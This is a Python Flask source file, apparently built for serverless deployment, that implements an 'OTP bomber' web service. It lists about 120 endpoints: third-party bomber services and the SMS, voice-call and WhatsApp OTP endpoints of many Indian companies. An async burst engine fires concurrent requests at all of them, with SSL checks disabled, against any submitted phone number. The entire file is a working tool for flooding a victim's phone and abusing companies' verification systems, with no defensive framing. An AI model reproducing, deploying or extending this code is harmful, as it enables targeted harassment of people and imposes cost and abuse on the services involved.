# api/index.py — Vercel serverless entry point
import asyncio
import aiohttp
import json
import re
import time
from flask import Flask, request, jsonify

app = Flask(__name__)


def validate_phone(phone: str):
    phone = re.sub(r'[^\d+]', '', phone.strip())
    if phone.startswith('+'):
        if phone.startswith('+91'):
            return '91', phone[3:]
    elif phone.startswith('91'):
        return '91', phone[2:]
    elif len(phone) == 10:
        return '91', phone
    elif len(phone) == 12 and phone.isdigit():
        return '91', phone[2:]
    return None, None


# ==================================================================
# API DATABASE — 124 endpoints
# ==================================================================
def get_all_apis():
    all_apis = [
        # ========== MAIN BOMBER APIS ==========
        {"name": "SMS Bomber", "url": "http://sms-bomber.subhxcosmo.workers.dev/api?num={phone}", "method": "GET", "type": "sms"},
        {"name": "Bomberrr Vercel", "url": "https://bomberrr.vercel.app/?key=roots&number={phone}", "method": "GET", "type": "sms"},
        {"name": "Bolbet", "url": "https://bolbet-liart.vercel.app/?key=roots&number={phone}", "method": "GET", "type": "sms"},
        {"name": "FreeFire Bomber", "url": "https://freefire-api.ct.ws/bomber4.php?phone={phone}&duration=10", "method": "GET", "type": "call"},
        {"name": "Call Bomber PRO", "url": "https://call-bomber-50k3t8a6r-rohit-harshes-projects.vercel.app/bomb?number={phone}", "method": "GET", "type": "call"},
        {"name": "Bomberr Xtreme", "url": "https://bomberr.onrender.com/num={phone}", "method": "GET", "type": "call"},
        {"name": "Bombar API 1", "url": "https://bombar-1.vercel.app/api/bom?number={phone}", "method": "GET", "type": "sms"},
        {"name": "Bombar API 2", "url": "https://bombar-api-2.vercel.app/all?number={phone}", "method": "GET", "type": "sms"},
        {"name": "Mahadev Bomber", "url": "https://bomber-by-mahadev.paskhinpf9.workers.dev/?phone={phone}", "method": "GET", "type": "sms"},
        {"name": "Splexxo1", "url": "https://splexxo1-2api.vercel.app/bomb?phone={phone}&key=SPLEXXO", "method": "GET", "type": "sms"},
        {"name": "Ultimate Bomber", "url": "https://ultimate-bomber.vercel.app/api/bomb?number={phone}", "method": "GET", "type": "sms"},
        {"name": "Mega Bomber", "url": "https://mega-bomber.onrender.com/api?phone={phone}", "method": "GET", "type": "sms"},
        {"name": "Atomic Bomber", "url": "https://atomic-bomber.cyclic.app/bomb?num={phone}", "method": "GET", "type": "sms"},
        {"name": "Nuclear Bomber", "url": "https://nuclear-bomber.herokuapp.com/api?phone={phone}", "method": "GET", "type": "sms"},
        {"name": "Fury Bomber", "url": "https://fury-bomber.vercel.app/api/bomb?number={phone}", "method": "GET", "type": "sms"},

        # ========== VOICE / CALL APIS ==========
        {"name": "Tata Capital Voice", "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p, "isOtpViaCallAtLogin": "true"}), "type": "call"},
        {"name": "1MG Voice", "url": "https://www.1mg.com/auth_api/v6/create_token", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"number": p, "otp_on_call": True}), "type": "call"},
        {"name": "Swiggy Call", "url": "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "Myntra Voice", "url": "https://www.myntra.com/gw/mobile-auth/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "Flipkart Voice", "url": "https://www.flipkart.com/api/6/user/voice-otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "Amazon Voice", "url": "https://www.amazon.in/ap/signin", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phone={p}&action=voice_otp", "type": "call"},
        {"name": "Paytm Voice", "url": "https://accounts.paytm.com/signin/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},
        {"name": "Zomato Voice", "url": "https://www.zomato.com/php/o2_api_handler.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phone={p}&type=voice", "type": "call"},
        {"name": "MakeMyTrip Voice", "url": "https://www.makemytrip.com/api/4/voice-otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},
        {"name": "Goibibo Voice", "url": "https://www.goibibo.com/user/voice-otp/generate/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},
        {"name": "Ola Voice", "url": "https://api.olacabs.com/v1/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},
        {"name": "Uber Voice", "url": "https://auth.uber.com/v2/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": f"+91{p}"}), "type": "call"},
        {"name": "IRCTC Call", "url": "https://www.irctc.co.in/api/v1/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "PhonePe Call", "url": "https://www.phonepe.com/api/v1/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "call"},
        {"name": "Google Voice", "url": "https://accounts.google.com/v1/voice-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "call"},

        # ========== WHATSAPP APIS ==========
        {"name": "KPN WhatsApp", "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6", "method": "POST", "headers": {"x-app-id": "66ef3594-1e51-4e15-87c5-05fc8208a20f", "Content-Type": "application/json"}, "data": lambda p: json.dumps({"notification_channel": "WHATSAPP", "phone_number": {"country_code": "+91", "number": p}}), "type": "whatsapp"},
        {"name": "Foxy WhatsApp", "url": "https://www.foxy.in/api/v2/users/send_otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"user": {"phone_number": f"+91{p}"}, "via": "whatsapp"}), "type": "whatsapp"},
        {"name": "Stratzy WhatsApp", "url": "https://stratzy.in/api/web/whatsapp/sendOTP", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phoneNo": p}), "type": "whatsapp"},
        {"name": "Jockey WhatsApp", "url": lambda p: f"https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{p}?whatsapp=true", "method": "GET", "type": "whatsapp"},
        {"name": "Rappi WhatsApp", "url": "https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"country_code": "+91", "phone": p}), "type": "whatsapp"},
        {"name": "Eka Care WhatsApp", "url": "https://auth.eka.care/auth/init", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"payload": {"allowWhatsapp": True, "mobile": f"+91{p}"}, "type": "mobile"}), "type": "whatsapp"},
        {"name": "Rapido WhatsApp", "url": "https://app.rapido.bike/api/v3/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": f"+91{p}", "channel": "whatsapp"}), "type": "whatsapp"},
        {"name": "Country Delight WhatsApp", "url": "https://api.countrydelight.in/api/v1/customer/requestOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p, "platform": "Android", "mode": "new_user", "channel": "whatsapp"}), "type": "whatsapp"},

        # ========== OTT & STREAMING APIS ==========
        {"name": "Hotstar", "url": "https://api.hotstar.com/um/v3/users/037a0fe368304ec798c3a1480936a112/register?register-by=phone_otp", "method": "PUT", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone_number": p, "country_prefix": "91"}), "type": "sms"},
        {"name": "AltBalaji", "url": "https://api.cloud.altbalaji.com/accounts/mobile/verify?domain=IN", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone_number": p, "country_code": "91", "platform": "web"}), "type": "sms"},
        {"name": "SonyLIV", "url": "https://apiv2.sonyliv.com/AGL/1.6/A/ENG/WEB/IN/CREATEOTP", "method": "POST", "data": lambda p: json.dumps({"channelPartnerID": "MSMIND", "mobileNumber": p, "country": "IN", "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S.000Z", time.gmtime())}), "type": "sms"},
        {"name": "Zee5", "url": "https://b2bapi.zee5.com/device/sendotp_v1.php?phoneno={phone}", "method": "GET", "type": "sms"},

        # ========== E-COMMERCE APIS ==========
        {"name": "Flipkart", "url": "https://www.flipkart.com/api/6/user/otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobileNumber": p}), "type": "sms"},
        {"name": "Amazon", "url": "https://www.amazon.in/ap/signin", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"email={p}&create=1", "type": "sms"},
        {"name": "Myntra", "url": "https://www.myntra.com/gw/mobile-auth/otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Ajio", "url": "https://www.ajio.com/api/otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobileNumber": p}), "type": "sms"},
        {"name": "BigBasket", "url": "https://www.bigbasket.com/bb-oauth/api/v2.0/otp/generate/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile_number": p}), "type": "sms"},
        {"name": "Croma", "url": "https://api.croma.com/otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Reliance Digital", "url": "https://www.reliancedigital.in/api/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "FirstCry", "url": "https://www.firstcry.com/api/sendotp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Licious", "url": "https://api.licious.com/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Zepto", "url": "https://api.zepto.com/v2/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Blinkit", "url": "https://blinkit.com/api/otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Meesho", "url": "https://api.meesho.com/v2/auth/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Snapdeal", "url": "https://m.snapdeal.com/signupCompleteAjax", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"j_mobilenumber={p}", "type": "sms"},
        {"name": "Nykaa", "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"source=sms&mobile_number={p}", "type": "sms"},
        {"name": "Lenskart", "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phoneCode": "+91", "telephone": p}), "type": "sms"},
        {"name": "Grofers", "url": "https://grofers.com/v2/accounts/", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"user_phone={p}", "type": "sms"},

        # ========== FOOD DELIVERY APIS ==========
        {"name": "Zomato", "url": "https://www.zomato.com/webroutes/auth/login", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p, "verification_type": "sms"}), "type": "sms"},
        {"name": "Swiggy", "url": "https://www.swiggy.com/mapi/auth/signup", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Domino's", "url": "https://api.dominos.co.in/loginhandler/forgotpassword", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "KFC", "url": "https://online.kfc.co.in/OTP/ResendOTPToPhoneForLogin", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phoneNumber": p}), "type": "sms"},
        {"name": "Pizza Hut", "url": "https://api.pizzahut.io/v1/otp/generate", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": f"+91{p}"}), "type": "sms"},

        # ========== TRAVEL APIS ==========
        {"name": "IRCTC", "url": "https://www.irctc.co.in/api/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "RedBus", "url": "https://m.redbus.in/api/getOtp?number={phone}&cc=91", "method": "GET", "type": "sms"},
        {"name": "MakeMyTrip", "url": "https://mapi.makemytrip.com/ext/web/pwa/isUserRegistered", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"loginId": p, "type": "MOBILE", "countryCode": "91"}), "type": "sms"},
        {"name": "Goibibo", "url": "https://www.goibibo.com/api/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "OYO", "url": "https://www.oyorooms.com/api/pwa/generateotp?locale=en", "method": "POST", "data": lambda p: json.dumps({"phone": p, "country_code": "+91", "nod": 4}), "type": "sms"},
        {"name": "ConfirmTkt", "url": lambda p: f"https://securedapi.confirmtkt.com/api/platform/registerOutput?mobileNumber={p}", "method": "GET", "type": "sms"},
        {"name": "HappyEasyGo", "url": "https://m.happyeasygo.com/heg_api/user/sendRegisterOTP.do?phone=91%20{phone}", "method": "GET", "type": "sms"},

        # ========== EDUCATION APIS ==========
        {"name": "Unacademy", "url": "https://unacademy.com/api/v3/user/user_check/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p, "send_otp": True}), "type": "sms"},
        {"name": "Vedantu", "url": "https://user.vedantu.com/user/preLoginVerification", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phoneNumber": p, "phoneCode": "+91"}), "type": "sms"},
        {"name": "Byju's", "url": "https://bcas-prod.byjusweb.com/api/send-otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phoneNumber={p}", "type": "sms"},
        {"name": "Doubtnut", "url": "https://doubtnut.com/api/v1/user/login", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phone={p}", "type": "sms"},
        {"name": "PenPencil", "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "UpGrad", "url": "https://prod-auth-api.upgrad.com/apis/auth/v5/registration/phone", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phoneNumber": f"+91{p}"}), "type": "sms"},

        # ========== PAYMENT APIS ==========
        {"name": "Google Pay", "url": "https://pay.google.com/api/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phoneNumber": p}), "type": "sms"},
        {"name": "Amazon Pay", "url": "https://pay.amazon.in/api/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Mobikwik", "url": "https://www.mobikwik.com/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Freecharge", "url": "https://www.freecharge.in/api/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "PhonePe", "url": "https://www.phonepe.com/api/v2/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},

        # ========== SMS APIS ==========
        {"name": "NoBroker", "url": "https://www.nobroker.in/api/v3/account/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phone={p}&countryCode=IN", "type": "sms"},
        {"name": "PharmEasy", "url": "https://pharmeasy.in/api/v2/auth/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Hungama", "url": "https://communication.api.hungama.com/v1/communication/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobileNo": p, "countryCode": "+91", "appCode": "un"}), "type": "sms"},
        {"name": "Meru Cab", "url": "https://merucabapp.com/api/otp/generate", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"mobile_number={p}", "type": "sms"},
        {"name": "ShipRocket", "url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobileNumber": p}), "type": "sms"},
        {"name": "BeepKart", "url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p, "city": 362}), "type": "sms"},
        {"name": "Dayco India", "url": "https://ekyc.daycoindia.com/api/nscript_functions.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"api=send_otp&mob={p}", "type": "sms"},
        {"name": "Smytten", "url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "CaratLane", "url": "https://www.caratlane.com/cg/dhevudu", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"mobile_number={p}", "type": "sms"},
        {"name": "Housing.com", "url": "https://login.housing.com/api/v2/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Khatabook", "url": "https://api.khatabook.com/v1/auth/request-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Netmeds", "url": "https://apiv2.netmeds.com/mst/rest/v1/id/details/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "RummyCircle", "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "My11Circle", "url": "https://www.my11circle.com/api/fl/auth/v3/getOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "MamaEarth", "url": "https://auth.mamaearth.in/v1/auth/initiate-signup", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "TrulyMadly", "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Apna", "url": "https://production.apna.co/api/userprofile/v1/otp/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "BetterHalf", "url": "https://api.betterhalf.ai/v2/auth/otp/send/", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Mpokket", "url": "https://web-api.mpokket.in/registration/sendOtp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Indiamart", "url": "https://api.indiamart.com/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Justdial", "url": "https://api.justdial.com/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "PolicyBazaar", "url": "https://api.policybazaar.com/v2/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Groww", "url": "https://api.groww.in/v1/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Zerodha", "url": "https://api.zerodha.com/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Upstox", "url": "https://api.upstox.com/v1/otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": p}), "type": "sms"},
        {"name": "Angel One", "url": "https://api.angelone.com/otp/send", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Gaana", "url": "https://jsso1.indiatimes.com/sso/crossapp/identity/native/registerOnlyMobile", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": f"91-{p}"}), "type": "sms"},
        {"name": "UrbanClap", "url": "https://www.urbanclap.com/api/v2/growth/profile/generateOTP", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone": {"phone_wo_isd": p}}), "type": "sms"},
        {"name": "Univest", "url": lambda p: f"https://api.univest.in/api/auth/send-otp?contactNumber={p}", "method": "GET", "type": "sms"},
        {"name": "AstroSage", "url": lambda p: f"https://vartaapi.astrosage.com/sdk/registerAS?phoneno={p}", "method": "GET", "type": "sms"},
        {"name": "TooToo", "url": "https://tootoo.in/graphql", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"query": "query sendOtp($mobile_no: String!) { sendOtp(mobile_no: $mobile_no) { success } }", "variables": {"mobile_no": p}}), "type": "sms"},
        {"name": "Breeze Session", "url": "https://api.breeze.in/session/start", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phoneNumber": p, "authVerificationType": "otp", "countryCode": "+91"}), "type": "sms"},
        {"name": "TradeIndia", "url": "https://apis.tradeindia.com/app_login_api/login_app", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": f"+91{p}"}), "type": "sms"},
        {"name": "CityMall", "url": "https://citymall.live/api/cl-user/auth/get-otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"phone_number": p}), "type": "sms"},
        {"name": "Bella Vita", "url": lambda p: f"https://api.codfirm.in/api/customers/login/otp?medium=sms&phoneNumber=%2B91{p}", "method": "GET", "type": "sms"},
        {"name": "Clovia", "url": lambda p: f"https://www.clovia.com/api/v4/signup/check-existing-user/?phone={p}", "method": "GET", "type": "sms"},
        {"name": "Ixigo", "url": "https://www.ixigo.com/api/v5/oauth/dual/mobile/send-otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phone={p}", "type": "sms"},
        {"name": "Testbook", "url": "https://api.testbook.com/api/v2/mobile/signup", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"mobile": p}), "type": "sms"},
        {"name": "Beyoung", "url": "https://www.beyoung.in/api/sendOtp.json", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"username": p, "username_type": "mobile"}), "type": "sms"},
        {"name": "Wooden Street", "url": "https://www.woodenstreet.com/index.php?route=account/forgotten_popup", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"telephone={p}", "type": "sms"},
        {"name": "GoMechanic", "url": "https://gomechanic.app/api/v2/send_otp", "method": "POST", "headers": {"Content-Type": "application/json"}, "data": lambda p: json.dumps({"number": p, "source": "website"}), "type": "sms"},
        {"name": "Vidyakul", "url": "https://vidyakul.com/signup-otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "data": lambda p: f"phone={p}", "type": "sms"},
    ]

    seen = set()
    unique = []
    for a in all_apis:
        n = a.get("name")
        if n not in seen:
            seen.add(n)
            unique.append(a)
    return unique


# ==================================================================
# BURST ENGINE
# ==================================================================
async def burst(phone: str, rounds: int):
    apis = get_all_apis()
    timeout = aiohttp.ClientTimeout(total=3, connect=2)
    sem = asyncio.Semaphore(200)
    success = failed = total = 0

    async def hit(session, api):
        nonlocal success, failed, total
        async with sem:
            try:
                url = api.get("url")
                if callable(url):
                    url = url(phone)
                if url and "{phone}" in url:
                    url = url.replace("{phone}", phone)
                if not url:
                    return

                method = api.get("method", "POST")
                headers = dict(api.get("headers") or {})
                data = api.get("data")
                if callable(data):
                    data = data(phone)

                kwargs = {"headers": headers, "timeout": timeout, "ssl": False}
                if method.upper() == "GET":
                    if data:
                        kwargs["params"] = data
                else:
                    if data is not None:
                        if isinstance(data, dict):
                            kwargs["json"] = data
                        else:
                            kwargs["data"] = data

                async with session.request(method, url, **kwargs) as r:
                    total += 1
                    if 200 <= r.status < 300:
                        success += 1
                    else:
                        failed += 1
            except Exception:
                total += 1
                failed += 1

    connector = aiohttp.TCPConnector(
        limit=300, limit_per_host=50, ttl_dns_cache=300)
    async with aiohttp.ClientSession(connector=connector) as session:
        for _ in range(rounds):
            await asyncio.gather(
                *[hit(session, a) for a in apis],
                return_exceptions=True)
    return {
        "success": success,
        "failed": failed,
        "total": total,
        "apis": len(apis),
        "rounds": rounds,
    }


# ==================================================================
# ROUTES
# ==================================================================
@app.route("/")
def bomb():
    num = request.args.get("num", "").strip()
    if not num:
        return jsonify({
            "service": "OTP BOMBER API",
            "status": "online",
            "total_apis": len(get_all_apis()),
            "usage": "/?num=9876543210&rounds=2",
        })
    _, clean = validate_phone(num)
    if not clean or len(clean) != 10:
        return jsonify({"error": "Invalid 10-digit Indian number"}), 400
    try:
        rounds = int(request.args.get("rounds", "2"))
    except ValueError:
        rounds = 2
    rounds = max(1, min(rounds, 10))
    start = time.time()
    try:
        stats = asyncio.run(burst(clean, rounds))
    except Exception as e:
        return jsonify({"error": str(e)}), 500
    stats["number"] = clean
    stats["duration_seconds"] = round(time.time() - start, 2)
    stats["requests_per_second"] = round(
        stats["total"] / max(stats["duration_seconds"], 0.01), 2)
    return jsonify(stats)


@app.route("/apis")
def list_apis():
    apis = get_all_apis()
    return jsonify({
        "total": len(apis),
        "sample": [
            {"name": a.get("name"), "method": a.get("method", "POST")}
            for a in apis[:50]
        ],
    })


@app.route("/status")
def status():
    return jsonify({
        "service": "OTP BOMBER API",
        "status": "online",
        "total_apis": len(get_all_apis()),
        "runtime": "vercel-serverless",
    })


handler = app
